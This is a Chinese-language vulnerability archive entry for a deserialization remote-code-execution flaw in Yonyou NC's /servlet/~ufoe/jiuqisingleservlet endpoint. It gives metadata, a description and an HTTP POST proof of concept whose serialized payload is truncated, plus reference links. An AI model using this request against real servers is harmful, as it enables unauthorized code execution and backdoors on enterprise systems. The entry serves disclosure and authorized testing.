---
title: 用友 NC /servlet/~ufoe/jiuqisingleservlet 代码执行漏洞
cve: ''
severity: 严重
type: 代码执行
vendor: 用友
product: 用友NC
published: '2025-03-07'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/JsjthZdbg2P8lR77UJ5fGz_f_QdzMbqNGAFrbJmjxs4Ex9iou3z2qTsKU9vhbf-pb72JUBmm1zKwTG-zhbfVdZL1-aHmTPv8K00rr6JibiNz98o
references:
- https://cn-sec.com/archives/3885822.html
- https://cn-sec.com/archives/2930054.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://blog.csdn.net/qq_39573664/article/details/135362806
- https://zgao.top/%E7%94%A8%E5%8F%8B%E5%A4%9A%E4%B8%AA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E5%90%88%E9%9B%86/
- https://www.h3c.com/cn/d_202312/1978823_30003_0.htm
---

# 用友 NC /servlet/~ufoe/jiuqisingleservlet 代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JsjthZdbg2P8lR77UJ5fGz_f_QdzMbqNGAFrbJmjxs4Ex9iou3z2qTsKU9vhbf-pb72JUBmm1zKwTG-zhbfVdZL1-aHmTPv8K00rr6JibiNz98o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：代码执行
- **影响产品**：用友NC
- **收录日期**：2025-03-07
- **PoC 状态**：Public

## 描述

用友 NC 是一种商业级的企业资源规划云平台，为企业提供全面的管理解决方案，包括财务管理、采购管理、销售管理、人力资源管理等功能，实现企业的数字化转型和业务流程优化。用友 NC 存在反序列化代码执行漏洞，攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。

## PoC

```http
POST /servlet/~ufoe/jiuqisingleservlet HTTP/1.1
Host:

{{b64decode(rO0ABXNyABFqYXZhLnV0aWw)}}
```

独立文件：[`pocs/2025/2025_用友-nc-servlet-ufoe-jiuqisingleservlet-代码执行漏洞.http`](../../pocs/2025/2025_用友-nc-servlet-ufoe-jiuqisingleservlet-代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://cn-sec.com/archives/3885822.html
- https://cn-sec.com/archives/2930054.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://blog.csdn.net/qq_39573664/article/details/135362806
- https://zgao.top/%E7%94%A8%E5%8F%8B%E5%A4%9A%E4%B8%AA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E5%90%88%E9%9B%86/
- https://www.h3c.com/cn/d_202312/1978823_30003_0.htm
